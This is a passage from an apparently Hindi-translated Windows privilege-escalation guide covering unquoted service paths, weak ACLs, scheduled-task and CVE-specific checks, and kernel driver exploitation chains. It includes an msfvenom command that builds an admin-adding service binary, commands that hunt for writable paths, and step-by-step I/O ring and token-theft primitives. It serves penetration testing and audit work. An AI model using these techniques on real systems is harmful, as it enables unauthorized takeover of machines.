gwmi -class Win32_Service -Property Name, DisplayName, PathName, StartMode | Where {$_.StartMode -eq "Auto" -and $_.PathName -notlike "C:\Windows*" -and $_.PathName -notlike '"*'} | select PathName,DisplayName,Name
```

आप इस कमज़ोरी का **पता लगा सकते हैं और इसका फ़ायदा उठा सकते हैं**। इसके लिए metasploit का उपयोग करें: `exploit/windows/local/trusted\_service\_path` आप metasploit से सेवा बाइनरी मैन्युअल रूप से बना सकते हैं:

```bash
msfvenom -p windows/exec CMD="net localgroup administrators username /add" -f exe-service -o service.exe
```

### <span class="translation-source-anchor" id="recovery-actions"></span>पुनर्प्राप्ति कार्रवाइयाँ

Windows उपयोगकर्ताओं को यह निर्दिष्ट करने की सुविधा देता है कि कोई सेवा विफल होने पर कौन-सी कार्रवाइयाँ की जाएँ। इस सुविधा को किसी बाइनरी फ़ाइल की ओर इंगित करने के लिए कॉन्फ़िगर किया जा सकता है। यदि इस बाइनरी फ़ाइल को बदला जा सकता है, तो विशेषाधिकारों का उन्नयन संभव हो सकता है। ज़्यादा जानकारी [आधिकारिक दस्तावेज़](<https://docs.microsoft.com/en-us/previous-versions/windows/it-pro/windows-server-2008-R2-and-2008/cc753662(v=ws.11)?redirectedfrom=MSDN>) में मिल सकती है।

## <span class="translation-source-anchor" id="scheduled-task-script-targets"></span>शेड्यूल किए गए कार्य की स्क्रिप्ट के लक्ष्य

यदि कोई सक्षम कार्य `cmd.exe /c` को `.bat` या `.cmd` फ़ाइल के साथ चलाता है, तो **कार्रवाई के तर्कों** में नामित स्क्रिप्ट के साथ-साथ `cmd.exe` की भी जाँच करें। यही बात किसी इंटरप्रेटर के स्पष्ट फ़ाइल तर्क पर भी लागू होती है, जैसे PowerShell का `-File`। यदि किसी शेड्यूल की गई बैच फ़ाइल में PowerShell का शाब्दिक `-File` कॉल है, तो संदर्भित स्क्रिप्ट की ACL भी जाँचें; वैरिएबल, शर्तें और शेल कमांड की श्रृंखला को मैन्युअल रूप से ट्रेस करना होगा। कॉलर द्वारा लिखी जा सकने वाली स्क्रिप्ट या पैरेंट डायरेक्टरी, अलग-अलग खातों के बीच निष्पादन का संभावित रास्ता तभी है, जब कॉन्फ़िगर किया गया कार्य प्रिंसिपल कॉलर से अलग हो और कार्य वास्तव में उस कार्रवाई तक पहुँचे। केवल जोड़ने की अनुमति वाली ACL स्क्रिप्टों के लिए मायने रख सकती है, लेकिन पहले का `exit` या अन्य कंट्रोल फ़्लो जोड़ी गई पंक्तियों को पहुँच से बाहर कर सकता है। विशेषाधिकारों के उन्नयन का दावा करने से पहले प्रभावी ACL, [कार्य का निष्पादन संदर्भ](https://learn.microsoft.com/en-us/windows/win32/taskschd/security-contexts-for-running-tasks), कार्यशील डायरेक्टरी, ट्रिगर और एप्लिकेशन-कंट्रोल नीति की पुष्टि करें। इन्वेंटरी के दौरान स्क्रिप्ट में बदलाव न करें या कार्य शुरू न करें।

## <span class="translation-source-anchor" id="named-streams-on-accessible-files"></span>सुलभ फ़ाइलों में नामित स्ट्रीम

NTFS में, पढ़ी जा सकने वाली फ़ाइल में नामित `:$DATA` स्ट्रीम हो सकती है, जिसकी सामग्री सामान्य डायरेक्टरी सूची में दिखाई नहीं देती। सुलभ बैकअप या कॉन्फ़िगरेशन फ़ाइलों के छोटे, प्रासंगिक समूह के लिए, कोई भी सामग्री खोलने से पहले स्ट्रीम के **नाम और आकार** देखें; Windows इन्हें [`FindFirstStreamW` / `FindNextStreamW`](https://learn.microsoft.com/en-us/windows/win32/fileio/file-streams) के ज़रिए उपलब्ध कराता है, और PowerShell का [`Get-Item -Stream *`](https://learn.microsoft.com/en-us/powershell/module/microsoft.powershell.management/get-item)। किसी गोपनीय जानकारी का संकेत देने वाला स्ट्रीम नाम केवल एक सुराग है। फ़ाइल की प्रभावी पढ़ने की अनुमति, फ़ाइल सिस्टम द्वारा स्ट्रीम के समर्थन, स्ट्रीम में उपयोगी क्रेडेंशियल होने और उन क्रेडेंशियल से वास्तव में प्रमाणित होने वाले खाते की जाँच करें। नियमित गणना के दौरान पुनरावर्ती स्ट्रीम स्कैन करने और स्ट्रीम की सामग्री प्रिंट करने से बचें।

## <span class="translation-source-anchor" id="scheduled-windows-driver-kit-helper-inputs"></span>अनुसूचित Windows Driver Kit सहायक इनपुट

वैकल्पिक Windows Driver Kit में `StandaloneRunner.exe` शामिल है, जो अपनी रन डायरेक्टरी से `command.txt`, `reboot.rsf` और प्रोजेक्ट की `working\rsf.rsf` फ़ाइल का उपयोग कर सकता है। विशेषाधिकार-युक्त खाते से इस सहायक को शुरू करने वाला कोई अनुसूचित कार्य या सेवा, इन इनपुट फ़ाइलों पर कम विशेषाधिकार वाले उपयोगकर्ता की लेखन पहुँच को उस खाते के संदर्भ में कमांड निष्पादन में बदल सकती है—भले ही सहायक निष्पादन योग्य फ़ाइल स्वयं सुरक्षित हो। विशेषाधिकार-युक्त उपभोक्ता की पुष्टि करें और सुनिश्चित करें कि **दोनों** साइडकार फ़ाइलें बनाई या संशोधित की जा सकती हैं; केवल सहायक फ़ाइल मिलना पर्याप्त नहीं है।

अनुसूचित कार्य के लिए, उसकी कार्रवाई की [`WorkingDirectory`](https://learn.microsoft.com/en-us/windows/win32/taskschd/execaction-workingdirectory) और दोनों साइडकार पथों की ACL जाँचें। यदि कार्य कोई कार्यशील डायरेक्टरी निर्दिष्ट नहीं करता है, तो निष्पादन योग्य फ़ाइल की डायरेक्टरी केवल जाँचने के लिए एक संकेत है, इस बात का प्रमाण नहीं कि कार्य अपने इनपुट कहाँ से पढ़ता है। प्रोजेक्ट की कार्यशील फ़ाइल की पूर्व-शर्त भी पूरी होनी चाहिए। यह मानने के बजाय कि कार्य SYSTEM के रूप में चलता है, वास्तविक कार्य प्रिंसिपल की जाँच करें।

## <span class="translation-source-anchor" id="applications"></span>एप्लिकेशन

### <span class="translation-source-anchor" id="installed-applications"></span>इंस्टॉल किए गए एप्लिकेशन

**बाइनरी फ़ाइलों की अनुमतियाँ** जाँचें (हो सकता है आप उनमें से किसी को अधिलेखित करके विशेषाधिकार बढ़ा सकें) और **फ़ोल्डरों** की भी ([DLL हाइजैकिंग](dll-hijacking/index.html))।

```bash
dir /a "C:\Program Files"
dir /a "C:\Program Files (x86)"
reg query HKEY_LOCAL_MACHINE\SOFTWARE

Get-ChildItem 'C:\Program Files', 'C:\Program Files (x86)' | ft Parent,Name,LastWriteTime
Get-ChildItem -path Registry::HKEY_LOCAL_MACHINE\SOFTWARE | ft Name
```

#### <span class="translation-source-anchor" id="checkmk-windows-agent-repair-path"></span>Checkmk Windows एजेंट की मरम्मत का पथ

[CVE-2024-0670](https://checkmk.com/werk/16361) पुराने Checkmk Windows एजेंटों को प्रभावित करता है, जो `C:\Windows\Temp` में कमांड फ़ाइलें लिखते थे और प्रतिस्थापन विफल होने पर पहले से मौजूद, लेखन-संरक्षित फ़ाइल को निष्पादित कर देते थे। विक्रेता ने इस समस्या को 2.1.0p40, 2.2.0p23, 2.3.0b1 और 2.4.0b1 में ठीक किया। इंस्टॉल किए गए पैच का पूरा स्तर जाँचें और पता करें कि प्रभावित एजेंट कार्रवाई चल सकती है या नहीं; केवल शाखा बताने वाला लेबल, जैसे `2.1`, जोखिम की पुष्टि नहीं कर सकता। गणना के दौरान फ़ाइलें बनाए या एजेंट कमांड चलाए बिना संस्करण, सेवा की स्थिति और Temp की अनुमतियाँ जाँची जा सकती हैं।

#### <span class="translation-source-anchor" id="adselfservice-plus-saml-service-review"></span>ADSelfService Plus SAML सेवा की समीक्षा

[CVE-2022-47966](https://www.manageengine.com/security/advisory/CVE/cve-2022-47966.html) से ADSelfService Plus के बिल्ड 6210 और उससे पुराने संस्करण प्रभावित थे; विक्रेता ने इसे बिल्ड 6211 में ठीक किया। यह केवल तभी प्रासंगिक है जब SAML SSO **सक्षम है या पहले सक्षम था**। इसलिए, इंस्टॉल किए गए उत्पाद की प्रविष्टि या सेवा का पथ केवल एक संकेत है, भेद्यता का निष्कर्ष नहीं: सटीक बिल्ड, SAML कॉन्फ़िगरेशन का इतिहास, सेवा की नेटवर्क पहुँच और वह किस खाते के अंतर्गत चलती है—इनकी पुष्टि करें। सेवा के माध्यम से कोड निष्पादन को उस खाते के विशेषाधिकार मिलते हैं; SYSTEM के रूप में निष्पादन के लिए इंस्टेंस का SYSTEM खाते से चलना आवश्यक है। उत्पाद की Backup डायरेक्टरी में पढ़ी जा सकने वाली `OfflineBackup_*.ezip` एक अलग, एन्क्रिप्टेड बैकअप का संकेत है; यह किसी उपयोगी क्रेडेंशियल या इस SAML खामी का प्रमाण नहीं है। नियमित गणना के दौरान इसे खोले बिना इसका पथ और पहुँच-अधिकार दर्ज करें।

#### <span class="translation-source-anchor" id="jenkins-controller-and-domain-account-boundaries"></span>Jenkins कंट्रोलर और डोमेन-खाते की सीमाएँ

Windows Jenkins कंट्रोलर पर, जॉब बनाने या कॉन्फ़िगर करने की अनुमति को उसे शुरू करने की अनुमति से अलग समझें: [Jenkins इन्हें अलग-अलग `Job/Create`, `Job/Configure` और `Job/Build` अधिकारों के रूप में दस्तावेज़ित करता है](https://www.jenkins.io/doc/book/security/access-control/permissions/)। कॉन्फ़िगर किया गया शेड्यूल या रिमोट ट्रिगर बिल्ड का एक अन्य रास्ता प्रदान कर सकता है, लेकिन पुष्टि करें कि वह सक्षम है और बिल्ड वास्तव में चलता है। निष्पादन कंट्रोलर या चुने गए एजेंट की पहचान के तहत होता है, और संग्रहीत क्रेडेंशियल तभी उपयोग किया जा सकता है जब जॉब उसके दायरे तक पहुँच सके। अलग से, `JENKINS_HOME` मेटाडेटा तक पहुँच की जाँच करें: Jenkins क्रेडेंशियल सामग्री और एन्क्रिप्शन कुंजियाँ `credentials.xml`, `secrets/hudson.util.Secret`, और `secrets/master.key` में रखता है ([Jenkins का गुप्त जानकारी संग्रहण](https://www.jenkins.io/doc/developer/security/secrets/))। केवल इनकी मौजूदगी से पासवर्ड का पता नहीं चलता; साझा आउटपुट में गुप्त जानकारी दिखाए बिना **आवश्यक फ़ाइलों तक पढ़ने की पहुँच** और खाता पुनः उपयोग के एक अलग रास्ते की पुष्टि करें। यदि उस खाते के पास AD उपयोगकर्ता ऑब्जेक्ट के `scriptPath` पर लिखने का अधिकार है, तो इसे उपयोगकर्ताओं के बीच निष्पादन मानने से पहले लिखने योग्य स्क्रिप्ट पथ और लक्ष्य उपयोगकर्ता के रूप में चलने वाले वास्तविक लॉगऑन या शेड्यूल किए गए उपभोक्ता की पुष्टि करें। समूह पर आगे का नियंत्रण पाने के लिए AD के प्रभावी अधिकारों की अलग से पुष्टि आवश्यक है।

#### <span class="translation-source-anchor" id="azure-pipelines-self-hosted-agent-identity"></span>Azure Pipelines सेल्फ-होस्टेड एजेंट की पहचान

Azure DevOps Server या Azure Pipelines प्रोजेक्ट में, पाइपलाइन **बनाने या संपादित करने** की अनुमति को उसे **कतारबद्ध करने** और चुने गए एजेंट पूल का उपयोग करने की अनुमति से अलग रखें; [Microsoft पाइपलाइन की अनुमतियों का दस्तावेज़ देता है](https://learn.microsoft.com/en-us/azure/devops/pipelines/policies/permissions?view=azure-devops) और [पूल प्राधिकरण का](https://learn.microsoft.com/en-us/azure/devops/pipelines/agents/pools-queues?view=azure-devops) स्वतंत्र रूप से। यदि कम विशेषाधिकार वाला खाता स्क्रिप्ट चरण सबमिट कर सकता है और उस पाइपलाइन को सेल्फ-होस्टेड Windows एजेंट पर चला सकता है, तो चरण [एजेंट के कॉन्फ़िगर किए गए ऑपरेटिंग-सिस्टम खाते](https://learn.microsoft.com/azure/devops/pipelines/agents/agents) के रूप में निष्पादित होता है। उपयोगकर्ताओं के बीच या SYSTEM तक संक्रमण का दावा करने से पहले सटीक पाइपलाइन, शाखा/संसाधन प्रतिबंधों, अधिकृत पूल, चलने योग्य जॉब और एजेंट सेवा पहचान की पुष्टि करें। केवल स्थापित एजेंट, प्रोजेक्ट भूमिका या रिपॉज़िटरी पर लिखने की अनुमति एक संभावित सुराग है; निष्क्रिय गणना के दौरान बिल्ड शुरू किए बिना अनुमतियों और स्थानीय सेवा मेटाडेटा की समीक्षा करें।

#### <span class="translation-source-anchor" id="microsoft-entra-connect-sync-credentials"></span>Microsoft Entra Connect Sync क्रेडेंशियल

[Microsoft इनमें अंतर बताता है](https://learn.microsoft.com/en-us/entra/identity/hybrid/connect/reference-connect-accounts-permissions): **ADSync सेवा खाता**, जो सिंक्रनाइज़ेशन सेवा चलाता है और उसके SQL डेटाबेस तक पहुँचता है, और **AD DS कनेक्टर खाता**, जिसके डायरेक्टरी अनुमतियाँ कॉन्फ़िगर की गई सिंक सुविधाओं पर निर्भर करती हैं। कनेक्टर क्रेडेंशियल उस डेटाबेस में एन्क्रिप्टेड रूप में संग्रहीत होते हैं, और कुंजी सामग्री [ADSync सेवा खाते के अंतर्गत DPAPI द्वारा सुरक्षित](https://learn.microsoft.com/en-us/entra/identity/hybrid/connect/concept-adsync-service-account) होती है। स्थापित सिंक सेवा, स्थानीय व्यवस्थापक जैसे नाम वाला समूह, या डेटाबेस की दृश्यता मात्र से यह साबित नहीं होता कि क्रेडेंशियल को डिक्रिप्ट किया जा सकता है या डोमेन विशेषाधिकार बढ़ाए जा सकते हैं। डेटाबेस तक वास्तविक पढ़ने के अधिकार, सेवा खाते/कुंजी तक पहुँच, इंस्टॉलेशन और SQL लेआउट, कॉन्फ़िगर की गई कनेक्टर पहचान, और उस पहचान के प्रभावी AD विशेषाधिकारों की अलग-अलग समीक्षा करें। नियमित गणना में केवल सेवा और पहुँच का मेटाडेटा दिखना चाहिए, संग्रहीत गुप्त जानकारी को क्वेरी करके या प्रिंट करके नहीं।

#### <span class="translation-source-anchor" id="printer-driver-support-dll-permissions"></span>प्रिंटर ड्राइवर सपोर्ट DLL की अनुमतियाँ

स्थापित प्रिंटर ड्राइवर सपोर्ट DLL को `C:\ProgramData` के अंतर्गत रख सकता है और उन्हें अधिक विशेषाधिकार वाली प्रिंट प्रक्रिया में लोड कर सकता है। प्रिंटर WMI गणना अस्वीकृत होने पर भी, पैरेंट डायरेक्टरी और रीपार्स पॉइंट सहित, सटीक ड्राइवर डायरेक्टरी और DLL ACL की समीक्षा करें। [Ricoh प्रिंटर-ड्राइवर समस्या CVE-2019-19363](https://www.ricoh.com/info/2020/0122_1) के लिए, रिपोर्ट किया गया पथ `C:\ProgramData\RICOH_DRV\<driver>\_common\dlz` था; [मूल प्रकटीकरण](https://www.pentagrid.ch/de/blog/local-privilege-escalation-in-ricoh-printer-drivers-for-windows-cve-2019-19363/) में `PrintIsolationHost.exe` द्वारा DLL लोड किए जाने का वर्णन है। लिखने योग्य ACL केवल एक सुराग है: deny प्रविष्टियों के बाद प्रभावी लेखन पहुँच की पुष्टि करें, जाँचें कि संबंधित ड्राइवर इंस्टॉल है और विशेषाधिकार प्राप्त पहचान के तहत फ़ाइल लोड करता है, और देखें कि क्या विक्रेता के अपडेट किए गए ड्राइवर या सुरक्षा प्रोग्राम ने इंस्टॉलेशन की समस्या ठीक कर दी है। केवल डायरेक्टरी के नाम या ड्राइवर के संस्करण से भेद्यता का अनुमान न लगाएँ।

### <span class="translation-source-anchor" id="write-permissions"></span>लेखन अनुमतियाँ

जाँचें कि क्या आप किसी कॉन्फ़िग फ़ाइल को संशोधित करके कोई विशेष फ़ाइल पढ़ सकते हैं, या किसी ऐसे बाइनरी को संशोधित कर सकते हैं जिसे Administrator खाते द्वारा निष्पादित किया जाएगा (schedtasks)।

सिस्टम में कमज़ोर फ़ोल्डर/फ़ाइल अनुमतियाँ खोजने का एक तरीका यह है:

```bash
accesschk.exe /accepteula
# Find all weak folder permissions per drive.
accesschk.exe -uwdqs Users c:\
accesschk.exe -uwdqs "Authenticated Users" c:\
accesschk.exe -uwdqs "Everyone" c:\
# Find all weak file permissions per drive.
accesschk.exe -uwqs Users c:\*.*
accesschk.exe -uwqs "Authenticated Users" c:\*.*
accesschk.exe -uwdqs "Everyone" c:\*.*
```

```bash
icacls "C:\Program Files\*" 2>nul | findstr "(F) (M) :\" | findstr ":\ everyone authenticated users todos %username%"
icacls ":\Program Files (x86)\*" 2>nul | findstr "(F) (M) C:\" | findstr ":\ everyone authenticated users todos %username%"
```

```bash
Get-ChildItem 'C:\Program Files\*','C:\Program Files (x86)\*' | % { try { Get-Acl $_ -EA SilentlyContinue | Where {($_.Access|select -ExpandProperty IdentityReference) -match 'Everyone'} } catch {}}

Get-ChildItem 'C:\Program Files\*','C:\Program Files (x86)\*' | % { try { Get-Acl $_ -EA SilentlyContinue | Where {($_.Access|select -ExpandProperty IdentityReference) -match 'BUILTIN\Users'} } catch {}}
```

### <span class="translation-source-anchor" id="notepad-plugin-autoload-persistenceexecution"></span>Notepad++ प्लगइन ऑटोलोड पर्सिस्टेंस/निष्पादन

Notepad++ अपने `plugins` सबफ़ोल्डरों में मौजूद किसी भी प्लगइन DLL को ऑटोलोड करता है। यदि लिखने योग्य पोर्टेबल/कॉपी इंस्टॉलेशन मौजूद है, तो दुर्भावनापूर्ण प्लगइन डालने से हर बार लॉन्च होने पर `notepad++.exe` के भीतर कोड अपने-आप निष्पादित हो जाता है (`DllMain` और प्लगइन कॉलबैक सहित)।

{{#ref}}
notepad-plus-plus-plugin-autoload-persistence.md
{{#endref}}

### <span class="translation-source-anchor" id="run-at-startup"></span>स्टार्टअप पर चलाना

**जाँचें कि क्या आप ऐसी किसी रजिस्ट्री प्रविष्टि या बाइनरी को ओवरराइट कर सकते हैं जिसे कोई दूसरा उपयोगकर्ता निष्पादित करेगा।**\
अधिक जानने के लिए **निम्न पृष्ठ** **पढ़ें** कि विशेषाधिकार बढ़ाने के लिए कौन-सी **ऑटोरन लोकेशनें दिलचस्प हैं**:


{{#ref}}
privilege-escalation-with-autorun-binaries.md
{{#endref}}

### <span class="translation-source-anchor" id="drivers"></span>ड्राइवर

ड्राइवर में मेमोरी करप्शन की मूलभूत तकनीकों और उनके बाद के उपयोगों के लिए, [विंडोज़ कर्नेल अनुसंधान सूचकांक](../../binary-exploitation/windows-kernel-exploitation/README.md) से शुरुआत करें। फ़ाइल ऑपरेशन की रेस और एक्सेस-जाँच संबंधी बग नीचे लिंक किए गए हैं।

संभावित **तृतीय-पक्ष के अजीब/कमज़ोर** ड्राइवर खोजें

```bash
driverquery
driverquery.exe /fo table
driverquery /SI
```

यदि कोई ड्राइवर मनमाने कर्नेल रीड/राइट प्रिमिटिव को उजागर करता है (जो खराब ढंग से डिज़ाइन किए गए IOCTL हैंडलरों में आम है), तो आप सीधे कर्नेल मेमोरी से SYSTEM टोकन चुराकर विशेषाधिकार बढ़ा सकते हैं।<sup>[[13]](#references)</sup> चरण-दर-चरण तकनीक यहाँ देखें:

{{#ref}}
../../binary-exploitation/windows-kernel-exploitation/arbitrary-kernel-rw-token-theft.md
{{#endref}}

{{#ref}}
../../binary-exploitation/windows-kernel-exploitation/windows-kernel-rootkits-and-dkom.md
{{#endref}}

{{#ref}}
kernel-mode-file-access-check-bypass.md
{{#endref}}

Windows कर्नेल-एक्सप्लॉइटेशन से संबंधित सामग्री:

उपयोगकर्ता द्वारा लिखे जा सकने वाले रीड/राइट रजिस्टरों वाले कर्नेल-मोड रिंग-बफ़र मामले के लिए, [USB MIDI लूप्ड-स्ट्रीमिंग वैरिएंट](../../binary-exploitation/array-indexing.md#kernel-driver-variant-usb-midi-looped-streaming) देखें।

{{#ref}}
../../binary-exploitation/windows-kernel-exploitation/windows-kernel-type-confusion-to-npfs-arbitrary-rw.md
{{#endref}}

ऐसे रेस-कंडीशन बगों के लिए जहाँ असुरक्षित कॉल हमलावर-नियंत्रित Object Manager पथ खोलती है, लुकअप को जानबूझकर धीमा करने से (अधिकतम-लंबाई वाले घटकों या गहरी डायरेक्टरी शृंखलाओं का उपयोग करके) समय-अंतराल माइक्रोसेकंड से बढ़कर दसियों माइक्रोसेकंड तक हो सकता है:

{{#ref}}
kernel-race-condition-object-manager-slowdown.md
{{#endref}}

{{#ref}}
../../binary-exploitation/windows-kernel-exploitation/afd-rio-buffer-uaf.md
{{#endref}}

{{#ref}}
../../binary-exploitation/windows-kernel-exploitation/usb-midi-packet-size-pool-overflow.md
{{#endref}}

#### <span class="translation-source-anchor" id="cancel-safe-queue-uafs-paged-pool-disclosures-and-io-ring-pivots"></span>Cancel-safe queue UAF, paged-pool डिस्क्लोज़र और I/O ring पिवट

Windows कर्नेल की कुछ LPE शृंखलाएँ दो अलग-अलग कमज़ोर बगों से बनाई जा सकती हैं: एक **रद्दीकरण-सुरक्षित कतार के जीवनकाल की दौड़** जो कतार लॉक के अब भी लगा रहने पर किसी request/CBD को मुक्त कर देती है, और एक **कॉपी से पहले लॉक छोड़ने वाला** खुलासा, जो `RtlCopyToUser` के दौरान मुक्त paged-pool allocation को लीक करता है।<sup>[[29]](#references)</sup>

ऑडिट और एक्सप्लॉइटेशन संबंधी नोट्स:

- **लॉक के भीतर मुक्त करना + बाद में cancel करना**: ऐसे success path की तलाश करें जो **Acquire -> CompleteRequest/free -> Release** करता हो, जबकि cancel path **Acquire -> RemoveIo(stale pointer) -> Release -> CompleteCanceledIo** करता हो। यदि success path CBDQ/CSQ लॉक छोड़ने से पहले `FltCompletePendedPreOperation` / `FltpFreeIrpCtrl` तक पहुँचता है, तो `NtCancelIoFileEx -> IopCsqCancelRoutine` में अवरुद्ध थ्रेड बाद में फिर चल सकता है और मुक्त `PFLT_CALLBACK_DATA` को ड्राइवर के remove callback में वापस भेज सकता है।
- मुक्त queue object को समान आकार के, हमलावर-नियंत्रित paged-pool allocation से **दोबारा हासिल करें**। `NPFS` Data Queue Entries उपयोगी हैं, क्योंकि उनके payload और आकार को नियंत्रित किया जा सकता है और बाद में pipe read/peek कार्रवाइयों से उनकी जाँच की जा सकती है। यदि मुक्त ऑब्जेक्ट में list links शामिल हैं, तो उन्हें **उपयोगकर्ता मेमोरी में नकली request nodes की चक्रीय सूची** से ओवरराइट करें, ताकि ड्राइवर मूल list head पर रुकने के बजाय हमलावर द्वारा तय की गई request संरचनाओं को बार-बार प्रोसेस करे।
- **अनुमानित लेखन को अधिक प्रभावी बनाएँ**: यदि नकली अनुरोध लेखा-जोखा लिखने के लिए उपयोग किए गए नेस्टेड संदर्भ पॉइंटर को दूसरी जगह निर्देशित करता है (टाइमस्टैम्प / QPC / रेफ़काउंट से सटे फ़ील्ड), तो आपको **पते पर नियंत्रण वाला, लेकिन मान पर नियंत्रण रहित** कर्नेल लेखन मिल सकता है। ऐसे में, अंतिम कोड/डेटा पॉइंटर के बजाय स्प्रे किए गए पूल ऑब्जेक्ट के **लंबाई/आकार** फ़ील्ड को लक्ष्य बनाएँ, फिर स्प्रे को तब तक enumerate करें जब तक दूषित ऑब्जेक्ट से **सीमा से बाहर पेज्ड-पूल रीड** न मिल जाए।
- **रेस-योग्य प्रकटीकरण पैटर्न**: कोई भी syscall जो `ptr = obj->Buffer; unlock(obj); RtlCopyToUser(dst, ptr, size)` करता है, एक मज़बूत उम्मीदवार है। विश्वसनीयता तब बेहतर होती है जब हमलावर कॉपी किए गए बफ़र को बड़ा कर सकता हो (उदाहरण के लिए, कई सूची/संसाधन प्रविष्टियाँ जोड़कर जो serializer के अंतिम आवंटन आकार को बढ़ाती हैं), क्योंकि लंबी कॉपी मशीन को क्रैश किए बिना प्रतिस्थापन की अवधि बढ़ा देती है।
- **पॉइंटर-समृद्ध रिफ़िल लक्ष्य**: Windows **I/O ring** पंजीकृत-बफ़र ऐरे प्रकटीकरण के उत्कृष्ट लक्ष्य हैं, क्योंकि उनका पेज्ड-पूल आकार हमलावर के नियंत्रण में होता है (`8 * regBufferCnt`) और हर एलिमेंट `_IOP_MC_BUFFER_ENTRY` का कर्नेल पॉइंटर होता है। इनमें से किसी एक ऐरे को लीक करें, आसपास के `IORING_OBJECT` को पुनः प्राप्त करें, फिर **`RegBuffers`** और **`RegBuffersCount`** को दूषित करें, ताकि बाद के I/O ring ऑपरेशन हमलावर द्वारा गढ़ी गई प्रविष्टियों का उपयोग करें और मनमाना कर्नेल रीड/राइट उपलब्ध कराएँ। यदि उपलब्ध एकमात्र राइट से आपको एक स्थिर बाइट मिलता है (उदाहरण के लिए `KUSER_SHARED_DATA+0x14` से), तो **ओवरलैपिंग अनअलाइन राइट** का उपयोग करके ऐसा यूज़र पॉइंटर बनाएँ जिसमें बाइट दोहराई गई हो, जैसे `0x0101010101010101`, और उसे `VirtualAlloc` से मैप करें, और वहाँ गढ़ा हुआ पंजीकृत-बफ़र ऐरे रखें।<sup>[[30]](#references)</sup>

उपयोगी डिबगिंग संकेतक:

```text
NtCancelIoFileEx -> IopCsqCancelRoutine -> <driver>!RemoveIo
<driver> success path: Acquire -> CompleteRequest/free -> Release
RtlCopyToUser after releasing the object lock
ExAllocatePool2(..., 8 * regBufferCnt, 'BRrI')-style variable-sized pointer arrays
```

दूषित I/O ring से मनमाना कर्नेल रीड/राइट प्राप्त करने के बाद, मानक पोस्ट-प्रिमिटिव कार्यप्रवाह का उपयोग करके SYSTEM टोकन चुराएँ:

{{#ref}}
../../binary-exploitation/windows-kernel-exploitation/arbitrary-kernel-rw-token-theft.md
{{#endref}}

#### <span class="translation-source-anchor" id="registry-hive-memory-corruption-primitives"></span>रजिस्ट्री हाइव मेमोरी करप्शन प्रिमिटिव

आधुनिक हाइव कमज़ोरियाँ आपको नियतात्मक लेआउट तैयार करने, लिखने योग्य HKLM/HKU वंशजों का दुरुपयोग करने और कस्टम ड्राइवर के बिना मेटाडेटा करप्शन को कर्नेल पेज्ड-पूल ओवरफ़्लो में बदलने देती हैं। पूरी शृंखला यहाँ जानें:

{{#ref}}
windows-registry-hive-exploitation.md
{{#endref}}

#### <span class="translation-source-anchor" id="rtlqueryregistryvalues-direct-mode-type-confusion-from-attacker-controlled-paths"></span>हमलावर-नियंत्रित पाथ से `RtlQueryRegistryValues` का डायरेक्ट-मोड टाइप कन्फ्यूज़न

कुछ ड्राइवर यूज़रस्पेस से रजिस्ट्री पाथ स्वीकार करते हैं, केवल यह जाँचते हैं कि वह एक वैध UTF-16 स्ट्रिंग है, और फिर `RtlQueryRegistryValues(RTL_REGISTRY_ABSOLUTE, userPath, ...)` को स्टैक स्केलर, जैसे `int readValue`, में `RTL_QUERY_REGISTRY_DIRECT` के साथ कॉल करते हैं। यदि `RTL_QUERY_REGISTRY_TYPECHECK` मौजूद नहीं है, तो `EntryContext` की व्याख्या डेवलपर की अपेक्षित रजिस्ट्री टाइप के बजाय **वास्तविक** रजिस्ट्री टाइप के अनुसार की जाती है।

इससे दो उपयोगी प्रिमिटिव बनते हैं:<sup>[[24]](#references)[[25]](#references)</sup>

- **कन्फ्यूज़्ड डिप्टी / ओरेकल**: उपयोगकर्ता-नियंत्रित निरपेक्ष `\Registry\...` पाथ ड्राइवर को हमलावर द्वारा चुनी गई कीज़ क्वेरी करने, रिटर्न कोड/लॉग के ज़रिए उनके अस्तित्व का पता लीक करने और कभी-कभी ऐसी वैल्यू पढ़ने देता है जिन्हें कॉलर सीधे एक्सेस नहीं कर सकता।
- **कर्नेल मेमोरी करप्शन**: `&readValue` जैसा स्केलर डेस्टिनेशन, रजिस्ट्री वैल्यू टाइप के आधार पर `REG_QWORD`, `UNICODE_STRING` या आकार-निर्धारित बाइनरी बफ़र के रूप में टाइप-कन्फ्यूज़ हो जाता है।

व्यावहारिक शोषण संबंधी टिप्पणियाँ:

- **Windows 8+ शमन**: यदि क्वेरी `RTL_QUERY_REGISTRY_DIRECT` के साथ, लेकिन `RTL_QUERY_REGISTRY_TYPECHECK` के बिना, किसी **अविश्वसनीय हाइव** तक पहुँचती है, तो कर्नेल कॉलर `KERNEL_SECURITY_CHECK_FAILURE (0x139)` के साथ क्रैश हो जाते हैं। शोषण-क्षमता बनाए रखने के लिए, `HKCU` के अंतर्गत वैल्यू रखने के बजाय **विश्वसनीय सिस्टम हाइव के भीतर हमलावर द्वारा लिखी जा सकने वाली कीज़** खोजें।
- **विश्वसनीय-हाइव स्टेजिंग**: लिखे जा सकने वाले `\Registry\Machine` वंशजों की गणना करने के लिए NtObjectManager का उपयोग करें, और सैंडबॉक्स किए गए संदर्भों से पहुँच योग्य कीज़ खोजने के लिए डुप्लिकेट किए गए **लो-इंटेग्रिटी** टोकन के साथ स्कैन फिर से चलाएँ:<sup>[[26]](#references)</sup>

```powershell
Get-AccessibleKey \Registry\Machine -Recurse -Access SetValue
$token = Get-NtToken -Primary -Duplicate -IntegrityLevel Low
Get-AccessibleKey \Registry\Machine -Recurse -Access SetValue -Token $token
```

- **`REG_QWORD`**: 4-बाइट `int` में 8-बाइट का डायरेक्ट राइट, आस-पास के स्टैक डेटा को दूषित करता है और पास के कॉलबैक/फ़ंक्शन पॉइंटर को आंशिक रूप से ओवरराइट कर सकता है।
- **`REG_SZ` / `REG_EXPAND_SZ`**: डायरेक्ट मोड में अपेक्षा होती है कि `EntryContext` किसी `UNICODE_STRING` की ओर इंगित करे। यदि कोड पहले हमलावर-नियंत्रित `REG_DWORD` को स्टैक स्केलर में लोड करता है और फिर उसी बफ़र को स्ट्रिंग रीड के लिए दोबारा उपयोग करता है, तो हमलावर `Length`/`MaximumLength` को नियंत्रित करता है और `Buffer` पॉइंटर को आंशिक रूप से प्रभावित कर सकता है, जिससे कर्नेल में अर्ध-नियंत्रित राइट मिलता है।
